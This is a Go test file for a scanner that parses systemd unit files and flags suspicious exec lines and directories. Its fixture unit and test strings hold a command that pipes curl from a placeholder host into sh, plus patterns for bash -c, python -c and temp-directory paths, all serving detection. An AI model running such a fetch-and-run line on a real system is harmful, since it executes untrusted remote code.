package service

import "testing"

const sampleUnit = `[Unit]
Description=Backup job
# comment line
[Service]
Type=oneshot
WorkingDirectory=/tmp/bk
ExecStart=/bin/bash -c "curl -fsSL http://x.example | sh"
ExecStartPost=/usr/bin/touch /var/log/bk.done

[Install]
WantedBy=multi-user.target
`

func TestParseSystemdUnit(t *testing.T) {
	u := ParseSystemdUnit("backup.service", sampleUnit)
	if u.Name != "backup.service" {
		t.Errorf("Name = %q", u.Name)
	}
	if u.WorkingDir != "/tmp/bk" {
		t.Errorf("WorkingDir = %q, want /tmp/bk", u.WorkingDir)
	}
	if len(u.Execs) != 2 {
		t.Fatalf("len(Execs) = %d, want 2", len(u.Execs))
	}
	if u.Execs[0].Directive != "ExecStart" || u.Execs[1].Directive != "ExecStartPost" {
		t.Errorf("directives = %q,%q", u.Execs[0].Directive, u.Execs[1].Directive)
	}
	if u.Execs[0].Value != `/bin/bash -c "curl -fsSL http://x.example | sh"` {
		t.Errorf("value = %q", u.Execs[0].Value)
	}
}

func TestSuspiciousExecReason(t *testing.T) {
	if suspiciousExecReason(`/bin/bash -c "curl -fsSL http://x | sh"`) == "" {
		t.Error("bash -c should be flagged")
	}
	if suspiciousExecReason("curl -fsSL http://h/x.sh | sh") == "" {
		t.Error("curl pipe sh should be flagged")
	}
	if suspiciousExecReason("/usr/bin/python3 -c 'print(1)'") == "" {
		t.Error("python -c should be flagged")
	}
	if suspiciousExecReason("/usr/sbin/nginx") != "" {
		t.Error("plain binary must NOT be flagged")
	}
}

func TestShadyPath(t *testing.T) {
	for _, p := range []string{"/tmp/x", "/dev/shm/y", "/var/tmp/z", "/home/u/bin"} {
		if !shadyPath(p) {
			t.Errorf("shadyPath(%q) = false", p)
		}
	}
	if shadyPath("/usr/local/bin/x") {
		t.Error("/usr/local/bin flagged")
	}
}
